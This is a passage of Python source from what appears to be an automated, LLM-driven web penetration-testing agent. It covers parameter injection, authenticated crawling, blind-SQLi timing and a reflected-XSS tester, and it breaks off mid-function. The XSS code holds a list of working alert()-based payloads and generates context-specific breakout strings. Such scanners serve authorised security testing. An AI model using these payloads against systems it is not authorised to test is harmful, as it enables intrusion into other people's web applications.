        """Resolve the scan target from the engine back-reference.

        ToolExecutor has no ``target`` attribute of its own (only the engine does),
        so bare ``self.target`` inside a handler is a latent AttributeError that
        ``execute()``'s try/except silently swallows — the reason api_spec's host
        fallback never actually worked. Always resolve through here instead.
        """
        t = getattr(self, "target", "")
        if not t and self._engine_ref is not None:
            t = getattr(self._engine_ref, "target", "")
        return t or ""

    @staticmethod
    def _set_url_param(url: str, param: str, raw_value: str, *, encode: bool = True) -> str:
        """Return `url` with `param` set to `raw_value`, REPLACING any existing value of that param
        and PRESERVING every sibling query parameter (mirrors web_audit InsertionPoint.mutate,
        mode='replace'). This is the single correct URL builder for every injection site — the old
        ad-hoc `f"{url}?{p}=v" if '?' not in url else f"{url}&{p}=v"` idiom produced duplicate params
        (`?id=1&id=payload`, dropped on first-wins backends) or, worse, a malformed double-`?`
        (`?id=1?id=payload`) that no triager can reproduce.

        encode=True (default) url-encodes `raw_value` exactly once. Pass encode=False for payloads that
        are DELIBERATELY pre-percent-encoded (CRLF `%0d%0a…`, double-encoded `..%252f`, `%00`) so they
        reach the server at the intended encoding level instead of being re-quoted (`%` -> `%25`)."""
        import urllib.parse as _up
        try:
            sp = _up.urlsplit(url)
        except Exception:
            # not a parseable URL — fall back to a well-formed single-param append
            sep = "&" if ("?" in url) else "?"
            v = _up.quote(raw_value, safe="") if encode else raw_value
            return f"{url}{sep}{param}={v}"
        pairs = _up.parse_qsl(sp.query, keep_blank_values=True)
        out, found = [], False
        for k, ov in pairs:
            if k == param:
                if not found:            # replace first occurrence, drop any duplicates
                    out.append((k, raw_value)); found = True
            else:
                out.append((k, ov))
        if not found:
            out.append((param, raw_value))
        if encode:
            query = _up.urlencode(out, quote_via=_up.quote)
        else:
            # keep pre-encoded values verbatim; only the newly-set param carries raw_value
            query = "&".join(f"{k}={v}" for k, v in out)
        return _up.urlunsplit((sp.scheme, sp.netloc, sp.path, query, sp.fragment))

    def _pick_param(self, url: str, args: dict) -> tuple[str, str, str]:
        """Resolve (base_url, param, baseline_value). Uses an explicit 'param' arg, else the first
        query parameter already in the URL. The returned base_url is the FULL original URL (query
        intact) so _inject_get can REPLACE the target param in place via _set_url_param while
        PRESERVING every sibling parameter — the old version stripped the query, dropping siblings
        and testing the param out of its real context (false negatives on multi-param endpoints)."""
        param = re.sub(r'[^A-Za-z0-9_.\-\[\]]', '', str(args.get("param", "")))[:120]
        bval = "1"
        if "?" in url:
            _, q = url.split("?", 1)
            first = None
            for kv in q.split("&"):
                if "=" in kv:
                    k, v = kv.split("=", 1)
                    if not first:
                        first = (k, v)
                    if param and k == param:
                        bval = v or "1"
            if not param and first:
                param, bval = first[0], (first[1] or "1")
        return url, param, bval

    def _inject_get(self, base: str, param: str, payload: str) -> str:
        """Build a GET test URL with `param`=`payload`, replacing any existing value of that param
        and keeping siblings (via the single correct builder _set_url_param)."""
        return self._set_url_param(base, param, payload, encode=True)

    @staticmethod
    def _mutate_request_body(raw: str, param: str, payload: str) -> str:
        """Replace one parameter in a captured form/JSON body and preserve all siblings."""
        import json
        import urllib.parse as _up
        raw = str(raw or "")
        if raw.lstrip().startswith(("{", "[")):
            try:
                value = json.loads(raw)
                cursor = value
                parts = param.split(".")
                final = parts[-1]
                for part in parts[:-1]:
                    if isinstance(cursor, dict):
                        cursor = cursor.setdefault(part, {})
                    elif isinstance(cursor, list) and part.isdigit():
                        cursor = cursor[int(part)]
                    else:
                        raise ValueError("JSON parameter path is not traversable")
                if isinstance(cursor, dict):
                    cursor[final] = payload
                    return json.dumps(value, separators=(",", ":"))
                if isinstance(cursor, list) and final.isdigit():
                    cursor[int(final)] = payload
                    return json.dumps(value, separators=(",", ":"))
            except (json.JSONDecodeError, IndexError, TypeError, ValueError):
                pass
        pairs = _up.parse_qsl(raw, keep_blank_values=True)
        if not pairs:
            return _up.urlencode({param: payload})
        out, replaced = [], False
        for key, old in pairs:
            if key == param and not replaced:
                out.append((key, payload))
                replaced = True
            else:
                out.append((key, old))
        if not replaced:
            out.append((param, payload))
        return _up.urlencode(out)

    def _send_param_request(
        self, url: str, param: str, payload: str, args: dict, *, payload_encoded: bool = False,
        include_response_headers: bool = False, follow: bool = False, timeout: int = 20,
        headers: dict | None = None, head: bool = False, extra: str = "",
    ) -> tuple[str, str, int]:
        """Send a parameter mutation as the discovered GET or POST request."""
        method = str(args.get("method") or ("POST" if args.get("data") else "GET")).upper()
        if method == "GET":
            target = self._set_url_param(url, param, payload, encode=not payload_encoded)
            return self._curl(target, include_response_headers=include_response_headers,
                              follow=follow, timeout=timeout, headers=headers, head=head, extra=extra)
        body = self._mutate_request_body(str(args.get("data") or ""), param, payload)
        request_headers = dict(args.get("headers") or {})
        request_headers.update(dict(headers or {}))
        if str(args.get("content_type") or "").lower() in {"json", "application/json"} \
                and (str(args.get("data") or "").lstrip().startswith("{")):
            request_headers.setdefault("Content-Type", "application/json")
        return self._curl(url, method=method, data=body, headers=request_headers,
                          include_response_headers=include_response_headers, follow=follow,
                          timeout=timeout, extra=extra)

    def _param_baseline(self, url: str, param: str, args: dict) -> str:
        raw = str(args.get("data") or "")
        if raw.lstrip().startswith("{"):
            try:
                import json
                obj = json.loads(raw)
                cursor = obj
                for part in param.split("."):
                    if isinstance(cursor, dict):
                        cursor = cursor.get(part)
                    elif isinstance(cursor, list) and part.isdigit():
                        cursor = cursor[int(part)]
                    else:
                        return "1"
                return str(cursor if cursor is not None else "1")
            except Exception:
                return "1"
        import urllib.parse as _up
        values = dict(_up.parse_qsl(raw, keep_blank_values=True))
        if param in values:
            return values[param] or "1"
        _, selected, current = self._pick_param(url, {"param": param})
        return current if selected else "1"

    def _is_anti_csrf_param(self, name: str) -> bool:
        """Anti-CSRF/session-token param check (module-level impl, shared with the
        engine's auto-detect) — such params must not be flagged for SQLi/XSS."""
        return _param_is_anti_csrf(name)

    def _identify_sql_error(self, body: str) -> str:
        low = (body or "").lower()
        for engine, sigs in self._SQL_ERROR_SIGNATURES.items():
            if any(s in low for s in sigs):
                return engine
        return ""

    @staticmethod
    def _looks_like_block(body: str) -> bool:
        """Heuristic: does this response look like a WAF block / rate-limit / generic error page
        rather than a real application response? Boolean- and diff-based oracles must reject these —
        a 429/403 block served to the FALSE probe otherwise reads as a phantom length-divergence
        'vulnerability'. Empty bodies are treated as blocked (no evidence to reason over)."""
        if not body or not body.strip():
            return True
        b = body.lower()
        markers = ("access denied", "request blocked", "request rejected", "forbidden",
                   "not acceptable", "rate limit", "too many requests", "429 ", "captcha",
                   "attention required", "cloudflare", "web application firewall", "mod_security",
                   "modsecurity", "incapsula", "imperva", "akamai", "unusual traffic",
                   "has been blocked", "your request looks")
        return any(m in b for m in markers)

    @staticmethod
    def _len_ratio(a: str, b: str) -> float:
        """Similarity by length (1.0 == identical length). Cheap, robust to dynamic
        content vs. the large deltas boolean-SQLi / NoSQLi bypass produce."""
        la, lb = len(a or ""), len(b or "")
        if la == 0 and lb == 0:
            return 1.0
        return min(la, lb) / max(la, lb) if max(la, lb) else 1.0

    def _timed_request(self, url: str, *, method=None, data=None, headers=None,
                       timeout: int = 25) -> tuple[float, str]:
        """(elapsed_seconds, http_status) for one request — for time-based blind
        detection. Auth-aware; body discarded server-side (-o /dev/null)."""
        out, err, _ = self._curl(
            url, method=method, data=data, headers=headers,
            include_response_headers=False, follow=False,
            extra="-o /dev/null -w '%{time_total}|%{http_code}'", timeout=timeout)
        m = re.search(r'([\d.]+)\|(\d{3})', out or "")
        if m:
            return float(m.group(1)), m.group(2)
        return 0.0, "0"

    def _already_tested(self, tool: str, url: str, param: str = "") -> bool:
        """Hard per-(tool, endpoint, param) guard for EXPENSIVE tools so the agent
        cannot loop the same heavy test — one live scan fired sqlmap at the same
        endpoint 7× (~minutes each). Normalises the URL first so '/fi/.?page=' and
        '/fi/?page=' count as one. Records on first call; True means 'already run'."""
        try:
            base = _normalize_url(url).split("?", 1)[0]
        except Exception:
            base = url
        if not param:
            try:
                base_full = _normalize_url(url)
                q = base_full.split("?", 1)[1] if "?" in base_full else ""
                param = ",".join(sorted(k.split("=")[0] for k in q.split("&") if k))
            except Exception:
                param = ""
        key = f"{tool}::{base}::{param}"
        if key in self._tested_targets:
            return True
        self._tested_targets.add(key)
        return False

    @staticmethod
    def _render_crawl_to_extra(page_result: dict, spa_result: dict, headers: dict = None,
                              raw_api_calls: list = None) -> list[dict]:
        """PURE converter: turn a ModernWebScanner render result into web_audit `extra_requests`
        [{method,url,body,content_type,headers}] so the deterministic auditor actively tests the
        dynamic endpoints the HTTP crawler can't see. Reads EVERY source ModernWebScanner exposes:
        raw api_calls (intercepted XHR/fetch WITH post bodies), categorized api_endpoints/api_calls,
        navigable links, forms, and SPA unique_endpoints. Kept pure (no browser) so it is unit-testable."""
        import urllib.parse as _up
        extra, seen = [], set()

        def _add(method: str, u: str, body: str = "", ctype: str = ""):
            if not u or not str(u).startswith("http"):
                return
            u = str(u).split("#")[0]
            key = (method, u, bool(body))
            if key in seen or len(extra) >= 150:
                return
            seen.add(key)
            extra.append({"method": method, "url": u, "body": body or "",
                          "content_type": ctype, "headers": dict(headers or {})})

        def _ctype_of(pd: str) -> str:
            s = (pd or "").lstrip()
            if s[:1] in "{[":
                return "json"
            return "form" if "=" in (pd or "") else ""

        # richest source first: raw intercepted XHR/fetch (carries the POST body + content-type)
        for c in (raw_api_calls or []):
            pd = c.get("post_data") or ""
            _add((c.get("method") or "GET").upper(), c.get("url", ""), pd, _ctype_of(pd))

        for src in (page_result or {}, spa_result or {}):
            # categorized api endpoints (url+method, body dropped by categorization) — both key spellings
            for c in (src.get("api_endpoints") or []) + (src.get("api_calls") or []):
                _add((c.get("method") or "GET").upper(), c.get("url", ""), "", "")
            # navigable links discovered after JS render (a[href], data-href, onclick) — GET endpoints
            for u in (src.get("links") or [])[:60]:
                _add("GET", u)
            for f in (src.get("forms") or []):
                act = f.get("action") or ""
                m = (f.get("method") or "GET").upper()
                inputs = {i.get("name"): (i.get("value") or "test")
                          for i in (f.get("inputs") or []) if i.get("name")}
                if m == "POST":
                    _add("POST", act, _up.urlencode(inputs), "form")
                elif inputs:
                    p = _up.urlparse(act)
                    merged = _up.parse_qsl(p.query, keep_blank_values=True) + list(inputs.items())
                    _add("GET", p._replace(query=_up.urlencode(merged)).geturl())
            for u in (src.get("unique_endpoints") or [])[:40]:
                _add("GET", u)
        return extra

    def _render_crawl_endpoints(self, url: str, headers: dict = None, max_pages: int = 10,
                                timeout_s: int = 60) -> tuple[list, str]:
        """Best-effort headless render-crawl (Playwright): render the page, intercept XHR/fetch, crawl
        SPA routes, and return (extra_requests, note). Never raises — degrades to ([], reason) when
        Playwright is unavailable or the render fails/times out, so the deterministic audit always runs."""
        if ModernWebScanner is None:
            return [], "render-crawl skipped (Playwright not installed)"
        try:
            pf = self._browser_preflight(url)
            if pf:
                return [], f"render-crawl skipped ({pf})"
        except Exception:
            return [], "render-crawl skipped (preflight failed)"
        try:
            import asyncio
            import concurrent.futures
            # CRAWL-1: hand the captured session to the browser so the render-crawl browses the
            # AUTHENTICATED app (otherwise it loads the login page and never maps the post-login
            # surface). When authenticated, crawl deeper so the app's menu → vuln endpoints are reached.
            _ck = dict(self._auth_cookies or {})
            _hd = dict(self._auth_headers or {})
            scanner = ModernWebScanner(headless=True, cookies=(_ck or None), extra_headers=(_hd or None))
            _max = max(max_pages, 18) if _ck else max_pages

            async def _go():
                try:
                    page = await scanner.scan_page(url)
                    spa = {}
                    try:
                        spa = await scanner.crawl_spa(url, max_pages=_max)
                    except Exception:
                        spa = {}
                    # Capture request bodies before closing the browser resources.
                    raw = list(getattr(scanner, "api_calls", []) or [])
                    return page, spa, raw
                finally:
                    await scanner.close()

            with concurrent.futures.ThreadPoolExecutor(max_workers=1) as pool:
                page, spa, raw = pool.submit(asyncio.run, _go()).result(timeout=timeout_s)
        except Exception as e:
            return [], f"render-crawl failed: {type(e).__name__}: {str(e)[:80]}"
        extra = self._render_crawl_to_extra(page, spa, headers, raw_api_calls=raw)
        return extra, f"render-crawl: {len(extra)} dynamic endpoint(s)/form(s) discovered"

    def _ingest_render_crawl_forms(self, base: str, max_pages: int = 18) -> int:
        """CRAWL-1 wiring: run the AUTHENTICATED deep render-crawl (the proven path — it reaches the
        full post-login menu) and fold every discovered form's fields into the KB as testable params,
        so the ORCH-4 coverage planner gets real vuln cells (/vulnerabilities/sqli/?id=1 …). The
        curl-based crawler misses the post-login menu here; the headless browser following the rendered
        links does not. Returns the number of param entries added. Best-effort, never raises."""
        if ModernWebScanner is None or not base:
            return 0
        eng = getattr(self, "_engine_ref", None)
        if not eng or not hasattr(eng, "kb"):
            return 0
        if self._browser_preflight(base):
            return 0
        try:
            import asyncio, concurrent.futures
            _ck = dict(self._auth_cookies or {})
            _hd = dict(self._auth_headers or {})
            sc = ModernWebScanner(headless=True, cookies=(_ck or None), extra_headers=(_hd or None))

            async def _go():
                try:
                    try:
                        await sc.scan_page(base)
                    except Exception:
                        pass
                    spa = {}
                    try:
                        spa = await sc.crawl_spa(base, max_pages=max_pages)
                    except Exception:
                        spa = {}
                    return spa
                finally:
                    await sc.close()

            with concurrent.futures.ThreadPoolExecutor(max_workers=1) as pool:
                spa = pool.submit(asyncio.run, _go()).result(timeout=150)
        except Exception as e:
            logger.warning(f"[render-crawl ingest] crawl failed ({type(e).__name__}: {str(e)[:80]}) — "
                           f"cookies={'set' if _ck else 'NONE'}")
            return 0

        _pages = spa.get("pages") or []
        _nforms = sum(len(p.get("forms") or []) for p in _pages)
        logger.info(f"[render-crawl ingest] authed crawl of {base}: {len(_pages)} page(s), {_nforms} form(s), "
                    f"cookies={'set' if _ck else 'NONE'}")
        _SKIP = {"__viewstate", "__viewstategenerator", "__eventvalidation", "__requestverificationtoken",
                 "authenticity_token", "csrf_token", "csrfmiddlewaretoken", "_token", "xsrf"}
        # SCOPE: a rendered page links out to third-party sites (DVWA → youtube/irongeek). Never feed
        # those to the KB — the planner would waste the budget running sqlmap against out-of-scope
        # hosts. Keep only the target host (or whatever the scope manager allows).
        import urllib.parse as _up
        _bhost = _up.urlparse(base).netloc
        _scope = getattr(self, "_scope", None)
        def _in_scope(u: str) -> bool:
            try:
                h = _up.urlparse(u).netloc
                if not h or h == _bhost:
                    return True
                if _scope is not None:
                    return bool(_scope.is_in_scope(u))
                return False
            except Exception:
                return False
        added = 0
        for p in (spa.get("pages") or []):
            purl = p.get("url") or ""
            if purl and not _in_scope(purl):
                continue
            if purl and purl not in eng.kb.urls_discovered:
                eng.kb.urls_discovered.append(purl)
            for f in (p.get("forms") or []):
                action = (f.get("action") or purl).split("#")[0]
                if action and not _in_scope(action):
                    continue
                method = (f.get("method") or "GET").upper()
                for inp in (f.get("inputs") or []):
                    nm = inp.get("name")
                    if not nm or nm.lower() in _SKIP:
                        continue
                    pe = (f"{action.split('?')[0]}?{nm}=1" if method == "GET"
                          else f"POST {action} -> {nm}")
                    if pe not in eng.kb.parameters_found:
                        eng.kb.parameters_found.append(pe)
                        added += 1
        return added

    def _browser_preflight(self, url: str) -> Optional[str]:
        """Return an actionable message if the browser (local Playwright) cannot be
        used for ``url``, else None. Routes the agent to the Kali-based curl tools
        instead of letting a browser tool fail silently."""
        if self._local_can_reach(url):
            return None
        out, _, _ = self._curl(url, head=True, timeout=8)
        if out and out.strip():
            return ("[browser unavailable for this target] Playwright runs on THIS host, which "
                    f"cannot reach {url} — but Kali can. Use crawl_and_extract_params / fetch_page / "
                    "xss_test / browser_xss-equivalent curl tools instead (they execute via Kali and "
                    "DO reach the target).")
        return (f"[unreachable] {url} responds neither from this host nor from Kali. "
                "Confirm the target is up and in scope before browser scanning.")

    def _local_can_reach(self, url: str, timeout: int = 6) -> bool:
        """Can the LOCAL host (where Playwright runs) actually reach ``url``?

        The curl-based tools execute on the Kali box over SSH, but the browser
        tools drive Playwright IN THIS PROCESS. When the two have different network
        views (very common: Kali is on the target VLAN, the host is not, or the
        host is behind a TLS-inspecting proxy) the browser tools would silently
        return empty pages. A 4xx/5xx is still 'reachable' — we only care that an
        HTTP response comes back at all.
        """
        response = None
        try:
            import urllib.request as _r, urllib.error as _e
            req = _r.Request(url, headers={"User-Agent": "Mozilla/5.0"}, method="GET")
            try:
                response = _r.urlopen(req, timeout=timeout)
                return True
            except _e.HTTPError as error:
                response = error
                return True  # got an HTTP status → reachable
        except Exception:
            return False
        finally:
            if response is not None:
                response.close()

    def _fetch_identity(self, url: str, cookie_str: str = "") -> tuple:
        """Fetch ``url`` AS a specific identity (explicit Cookie, no shared jar) and
        return (status, body_size, is_login_or_denied, body). ``cookie_str`` empty ==
        anonymous. Used to compare what different privilege levels can actually reach."""
        hdrs = {"Cookie": cookie_str} if cookie_str else None
        out, err, _ = self._curl(
            url, headers=hdrs, use_auth=False, include_response_headers=True,
            follow=False, timeout=15)
        resp = out or err or ""
        m = re.search(r'http/\d(?:\.\d)?\s+(\d{3})', resp, re.I)
        status = m.group(1) if m else "0"
        parts = resp.split("\r\n\r\n", 1)
        head = parts[0].lower() if parts else ""
        body = parts[1] if len(parts) > 1 else ""
        low = body.lower()
        is_login = False
        if status in ("301", "302", "303", "307", "308"):
            loc = re.search(r'location:\s*(.+)', head)
            if loc and any(k in loc.group(1).lower()
                           for k in ("login", "signin", "sign-in", "auth", "sso")):
                is_login = True
        if (('type="password"' in low or "type='password'" in low)
                and any(k in low for k in ("login", "sign in", "log in"))):
            is_login = True
        if any(k in low for k in ("please log in", "please sign in", "must be logged in",
                                  "unauthorized", "access denied", "forbidden",
                                  "not authorized", "permission denied")):
            is_login = True
        return status, len(body), is_login, body

    def _is_sensitive_path(self, url: str) -> bool:
        low = url.lower()
        return any(m in low for m in self._SENSITIVE_PATH_MARKERS)

    def _sensitive_urls_from_kb(self) -> list:
        urls = []
        try:
            if self._engine_ref and hasattr(self._engine_ref, "kb"):
                for u in self._engine_ref.kb.urls_discovered:
                    if self._is_sensitive_path(u) and u not in urls:
                        urls.append(u)
        except Exception:
            pass
        return urls

    def _ingest_web_audit(self, seed: str, result: dict, operations: list | None = None):
        """Fold web_audit's deterministic output into the KB: discovered URLs/params
        become testable surface, and confirmed (or high-confidence) findings flow
        through the engine's verifier + FP/dedup guards like any other finding."""
        eng = self._engine_ref
        if not eng or not hasattr(eng, "kb"):
            return
        try:
            for u in result.get("discovered", []):
                nu = _normalize_url(u)
                if nu and nu not in eng.kb.urls_discovered:
                    eng.kb.urls_discovered.append(nu)
                if "?" in (nu or ""):
                    base = nu.split("?")[0]
                    for pn, pv in re.findall(r'[?&](\w+)=([^&"\'<>\s]*)', nu):
                        pe = f"{base}?{pn}={pv}"
                        if pe not in eng.kb.parameters_found:
                            eng.kb.parameters_found.append(pe)
        except Exception as _e:
            logger.debug(f"[web_audit ingest urls] {_e}")

        # Preserve the crawled form/body attack surface as well as GET links.
        # Only parameter names are persisted here; credentials and token values
        # must not leak into the KB prompt/session inventory.
        try:
            from urllib.parse import parse_qsl, urlsplit
            for operation in operations or []:
                method = str(operation.get("method") or "GET").upper()
                op_url = _normalize_url(operation.get("url", ""))
                if not op_url:
                    continue
                body = str(operation.get("body") or "")
                names = list(dict.fromkeys(name for name, _ in parse_qsl(body, keep_blank_values=True)))
                if method == "POST" and names:
                    form = f"POST {op_url} ({', '.join(names[:12])})"
                    if form not in eng.kb.forms_found:
                        eng.kb.forms_found.append(form)
                base = urlsplit(op_url)._replace(query="", fragment="").geturl()
                for name in names:
                    if _param_is_anti_csrf(name):
                        continue
                    parameter = f"{base}?{name}="
                    if parameter not in eng.kb.parameters_found:
                        eng.kb.parameters_found.append(parameter)
        except Exception as _e:
            logger.debug(f"[web_audit ingest forms] {_e}")

        sev_ok = {"critical", "high", "medium", "low", "info"}
        for f in result.get("findings", []):
            try:
                verified = bool(f.get("verified"))
                conf = float(f.get("confidence", 0) or 0)
                # Ingest confirmed findings, or high-confidence passive ones; leave low-conf
                # passive noise (missing-header spam etc.) in the text summary only.
                if not verified and conf < 0.7:
                    continue
                raw_cat = (f.get("category") or "web").lower()
                technique = f.get("technique", "")
                # Header observations are configuration findings, not technology
                # fingerprints or confirmed exploits. Sharing the category also lets
                # the central dedup guard collapse passive/advanced duplicates.
                if raw_cat == "tech_fingerprint" and technique == "header_analysis":
                    cat = "headers"
                else:
                    cat = self._WEB_AUDIT_CAT_MAP.get(raw_cat, raw_cat)
                sev = (f.get("severity") or "medium").lower()
                if sev not in sev_ok:
                    sev = "medium"
                vuln_info = VULN_DB.get(cat)
                if vuln_info and vuln_info.cvss_score:
                    sev = cvss_severity(vuln_info.cvss_score)
                furl = f.get("url", "") or seed
                evidence = str(f.get("evidence", ""))
                # HSTS has no meaning on a plain-HTTP response.
                if (cat == "headers" and not furl.lower().startswith("https://")
                        and "strict-transport-security" in evidence.lower()):
                    continue
                fparam = f.get("param", "")
                fnd = Finding(
                    id=f"F{len(eng.kb.findings) + 1:03d}",
                    severity=sev, category=cat,
                    title=f"{cat.upper()} in '{fparam}' - {furl.split('/')[-1].split('?')[0][:40]}" if fparam
                          else f"{cat.upper()} - {furl.split('/')[-1].split('?')[0][:40] or furl}",
                    description=f"web_audit {technique} (deterministic engine, "
                                 f"verified={verified}, confidence={conf:.2f})",
                    evidence=evidence[:600],
                    url=furl, tool_used="web_audit",
                    timestamp=datetime.now().isoformat(),
                    exploitable=verified and cat in ACTIVE_FINDING_CATEGORIES,
                )
                fnd.param = fparam
                fnd.technique = technique
                fnd.confirmed = bool(verified)
                if verified and cat in {"sqli", "sql_injection"} and fparam:
                    import urllib.parse as _up
                    parsed_finding = _up.urlsplit(furl)
                    confirmed = getattr(self, "_confirmed_sqli", None)
                    if not isinstance(confirmed, dict):
                        confirmed = self._confirmed_sqli = {}
                    endpoint = confirmed.setdefault((parsed_finding.netloc, parsed_finding.path), {})
                    endpoint[fparam] = f.get("technique", "")
                    request_meta = getattr(self, "_confirmed_sqli_requests", None)
                    if not isinstance(request_meta, dict):
                        request_meta = self._confirmed_sqli_requests = {}
                    matching = next((
                        operation for operation in (operations or [])
                        if _normalize_url(operation.get("url", "")) and
                        _up.urlsplit(operation["url"]).netloc == parsed_finding.netloc and
                        _up.urlsplit(operation["url"]).path == parsed_finding.path and
                        (operation.get("method") == "GET"
                         or fparam in str(operation.get("body") or ""))
                    ), None)
                    if matching:
                        request_meta[(parsed_finding.netloc, parsed_finding.path, fparam)] = {
                            "method": matching.get("method") or "GET",
                            "url": matching.get("url") or furl,
                            "body": matching.get("body") or "",
                            "content_type": next((
                                value for key, value in (matching.get("headers") or {}).items()
                                if key.lower() == "content-type"
                            ), ""),
                            "headers": dict(matching.get("headers") or {}),
                            "technique": f.get("technique", ""),
                        }
                eng._verify_and_add_finding(
                    fnd, "web_audit", {"url": furl, "param": fparam}, evidence,
                    tool_confirmed=verified, tool_confirmed_strong=verified)
            except Exception as _e:
                logger.debug(f"[web_audit ingest finding] {_e}")

    def _xss_context_payloads(self, url: str, param: str) -> tuple[list, set]:
        """Reflect a benign alphanumeric marker, locate WHERE it lands in the
        response, and return breakout payloads tailored to that context (HTML text,
        tag attribute, inside <script>, or HTML comment). Context-aware testing finds
        reflected XSS that a single generic ``<script>`` payload misses (e.g. input
        reflected inside an attribute value or a JS string) and picks the exact
        breakout sequence for each — far deeper than firing one payload blindly."""
        import urllib.parse as _up
        import uuid as _uuid
        marker = "zqx" + _uuid.uuid4().hex[:8]
        can = _uuid.uuid4().hex[:6]
        tu = self._set_url_param(url, param, marker, encode=True)
        out, _, _ = self._curl(tu, include_response_headers=False, follow=False, timeout=15)
        body = out or ""
        if marker not in body:
            return [], set()
        contexts, payloads = set(), []
        for m in re.finditer(re.escape(marker), body):
            i = m.start()
            pre = body[max(0, i - 160):i]
            if pre.rfind("<script") > pre.rfind("</script"):          # inside <script>
                contexts.add("js")
                payloads += [f"</script><svg onload=alert({can})>", f"';alert({can})//",
                             f"\";alert({can})//", f"</script><script>alert({can})</script>"]
            elif pre.rfind("<!--") > pre.rfind("-->"):                # inside HTML comment
                contexts.add("comment")
                payloads += [f"--><svg onload=alert({can})>", f"--><script>alert({can})</script>"]
            elif pre.rfind("<") > pre.rfind(">"):                     # inside a tag (attribute)
                q = None
                for ch in reversed(pre):
                    if ch in "\"'":
                        q = ch
                        break
                    if ch in "<=":
                        break
                if q:
                    contexts.add("attribute")
                    payloads += [f"{q}><svg onload=alert({can})>",
                                 f"{q} autofocus onfocus=alert({can}) x={q}",
                                 f"{q} onmouseover=alert({can}) x={q}"]
                else:
                    contexts.add("tag")
                    payloads += [f"><svg onload=alert({can})>", f" onmouseover=alert({can}) "]
            else:                                                     # plain HTML text
                contexts.add("html")
                payloads += [f"<svg onload=alert({can})>", f"<img src=x onerror=alert({can})>"]
        seen, uniq = set(), []
        for p in payloads:
            if p not in seen:
                seen.add(p)
                uniq.append(p)
        return uniq, contexts

    def _summarize_web_surface(self, raw: str, base_url: str) -> str:
        """Build a compact, testable map of forms + parameterized URLs from a full
        HTML body. Emitted at the top of fetch_page output so the LLM sees a
        concrete attack surface (which params to fuzz on which endpoints) instead
        of having to scrape raw HTML by eye."""
        if not raw:
            return ""
        try:
            host = self._get_target().replace("http://", "").replace("https://", "").rstrip("/")
        except Exception:
            host = ""
        forms, param_urls = [], []
        seen_pu = set()
        # Forms: method + action + input names
        for fm in re.finditer(r'<form\b([^>]*)>(.*?)</form>', raw, re.I | re.S):
            attrs, inner = fm.group(1), fm.group(2)
            am = re.search(r'action=["\']([^"\']*)["\']', attrs, re.I)
            mm = re.search(r'method=["\']([^"\']*)["\']', attrs, re.I)
            action = (am.group(1) if am else "").strip() or base_url
            method = (mm.group(1).upper() if mm and mm.group(1) else "GET")
            names = re.findall(
                r'<(?:input|select|textarea)\b[^>]*\bname=["\']([^"\']+)["\']', inner, re.I)
            if names:
                forms.append(f"  {method} {action}  inputs: {', '.join(dict.fromkeys(names))}")
        # Parameterized links (?a=b) pointing at the in-scope host
        for m in re.finditer(r"""(?:href|action|src)=['"]([^'"]*\?[^'"]+)['"]""", raw, re.I):
            u = m.group(1)
            if not u.startswith("http") and host:
                u = f"http://{host}/{u.lstrip('./')}"
            if u not in seen_pu and (not host or host in u):
                seen_pu.add(u)
                param_urls.append(u)
        if not forms and not param_urls:
            return ""
        lines = ["[DISCOVERED ATTACK SURFACE]"]
        if forms:
            lines.append(f"FORMS ({len(forms)}):")
            lines.extend(forms[:15])
        if param_urls:
            lines.append(f"PARAM URLs ({len(param_urls)}):")
            lines.extend(f"  {u}" for u in param_urls[:20])
        return "\n".join(lines)

    def _tool_xss_test(self, args: dict) -> tuple[bool, str]:
        url = self._validate_url(args.get("url", ""))
        if not url:
            return False, "ERROR: Invalid URL"
        param = args.get("param", "")
        user_payload = args.get("payload", "")
        import urllib.parse
        # Context-aware first pass: detect where the parameter is reflected and try
        # breakout payloads matched to that exact context before the generic list.
        ctx_payloads, contexts = self._xss_context_payloads(url, param) if param else ([], set())
        # Comprehensive XSS payload list for bug bounty
        payloads = [
            '<script>alert(1)</script>',
            '"><script>alert(1)</script>',
            "'-alert(1)-'",
            '<img src=x onerror=alert(1)>',
            '"><img src=x onerror=alert(1)>',
            '<svg onload=alert(1)>',
            '"><svg/onload=alert(1)>',
            "javascript:alert(1)//",
            '<details open ontoggle=alert(1)>',
            '{{7*7}}',  # Template injection check
            '${7*7}',   # Template literal
            '<img src=x onerror=prompt(1)>',
            '"onmouseover="alert(1)',
            "';alert(String.fromCharCode(88,83,83))//",
        ]
        # Context-tailored payloads go FIRST (matched to where input is reflected).
        if ctx_payloads:
            payloads = ctx_payloads + payloads
        if user_payload and user_payload not in payloads:
            payloads.insert(0, user_payload)
        import uuid as _uuid
        confirmed = []
        max_try = 14 if ctx_payloads else 10

        def _xss_confirm(payload: str, *, method: str = "GET") -> bool:
            """Reflection-proof, context-aware confirmation. Inject a unique canary IMMEDIATELY
            before the breakout payload, then require the payload's STRUCTURAL head to appear
            VERBATIM (unencoded) right AFTER the canary in an HTML response. A reflection that is
            entity-encoded, lands in a non-executing context, or is merely echoed elsewhere on the
            page cannot place the raw breakout adjacent to our canary — which kills the old
            'payload appears anywhere unencoded' false positive. Content-type gated to HTML."""
            mark = "xq" + _uuid.uuid4().hex[:8]
            injected = mark + payload
            if method == "GET":
                turl = self._set_url_param(url, param, urllib.parse.quote(injected, safe=""), encode=False)
                out, _, _ = self._curl(turl, include_response_headers=True, follow=False, timeout=15)
            else:
                out, _, _ = self._send_param_request(
                    url, param, injected, args,
                    include_response_headers=True, follow=False, timeout=15)
            resp = out or ""
            parts = resp.split("\r\n\r\n", 1)
            headers = parts[0].lower() if parts else ""
            body = parts[1] if len(parts) > 1 else resp
            is_html = ("text/html" in headers or "application/xhtml" in headers
                       or "content-type" not in headers)
            if not is_html or not body:
                return False
            head = payload[:16]
            if not head:
                return False
            i = body.find(mark)
            while i != -1:
                seg = body[i + len(mark): i + len(mark) + len(head) + 6]
                # the structural head must survive VERBATIM and NOT be entity-escaped at the sink
                if head in seg and "&lt;" not in seg and "&gt;" not in seg and "&#" not in seg \
                        and "&quot;" not in seg and "&#x27;" not in seg:
                    return True
                i = body.find(mark, i + 1)
            return False

        requested_method = str(args.get("method") or ("POST" if args.get("data") else "GET")).upper()
        for payload in payloads[:max_try]:
            if payload in ("{{7*7}}", "${7*7}"):   # template probes handled by the SSTI block below
                continue
            if _xss_confirm(payload, method=requested_method):
                confirmed.append(payload)
                if len(confirmed) >= 2:
                    break
        # POST fallback — SAME reflection-proof, content-type-gated oracle (not bare reflection).
        if not confirmed and requested_method == "GET":
            for payload in payloads[:5]:
                if payload in ("{{7*7}}", "${7*7}"):
                    continue
                if _xss_confirm(payload, method="POST"):
                    confirmed.append(f"POST:{payload}")
                    break
        if confirmed:
